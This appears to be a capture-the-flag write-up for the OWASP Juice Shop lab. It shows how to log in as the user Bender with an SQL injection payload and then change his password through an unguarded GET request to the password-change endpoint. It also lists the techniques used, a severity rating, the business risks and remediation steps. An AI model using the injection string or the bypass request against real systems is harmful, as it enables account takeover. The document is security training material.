## methodology

### Steps followed
1. Login as Bender using SQL injection: `bender@juice-sh.op'--`
2. Navigate to the password change page at `/#/privacy-security/change-password`
3. Craft a GET request to change Bender's password without providing the current password:
  ```javascript
      fetch('https://ctf.juice.cyber.epitest.eu/rest/user/change-password?new=slurmCl4ssic&repeat=slurmCl4ssic', {
    method: 'GET',
    headers: {
      'Authorization': `Bearer ${localStorage.getItem('token')}`
    }
  })
  .then(r => r.json())
  .then(d => console.log(d))
  ```
4. Send the GET request via the browser console

### Techniques used
- **SQL Injection**
- **Broken Access Control**
- **HTTP Parameter Manipulation**
- **Authentication Bypass**

### Tools used
- Web Browser
- Browser Console
- Fetch API

## vulnerabilities

### Vulnerability type
- **Broken Authentication**
- **Insufficient Authorization**

### Affected components
- Password change endpoint (`/rest/user/change-password`)
- Current password verification logic
- HTTP method validation
- Authorization mechanism

### Severity level
- **$$\color{#FFB302}{\text{High}}$$**: Allows changing user passwords without knowing current password, allowing account takeover

## risks

### Business impact
- **Account takeover**: Attacker can change any user's password after initial access
- **Privilege escalation**: Once inside an account, permanent access can be established
- **Session persistence**: Password changes without current password enable persistent backdoor access
- **Identity theft**: Complete account control without legitimate user's knowledge
- **Trust violation**: Users' password protection mechanisms are bypassed

## actions

### Risk mitigation strategies
- Always require current password for password changes
- Add email notification for password changes
- Implement password change rate limiting

### Remediation fixes
- Enforce current password verification:
- Use POST method only for password changes
- Remove GET method support for password change endpoint
- Add multi factor authentication for password changes
- Send email notification on password change

### Best security practices
- Never allow password changes without verifying current password
- Implement proper http method validation
- Send email notifications for security critical changes
- Implement password change cooldown periods
- Log all password change attempts with IP addresses
- Implement account activity monitoring
- Use multi factor authentication for sensitive operations
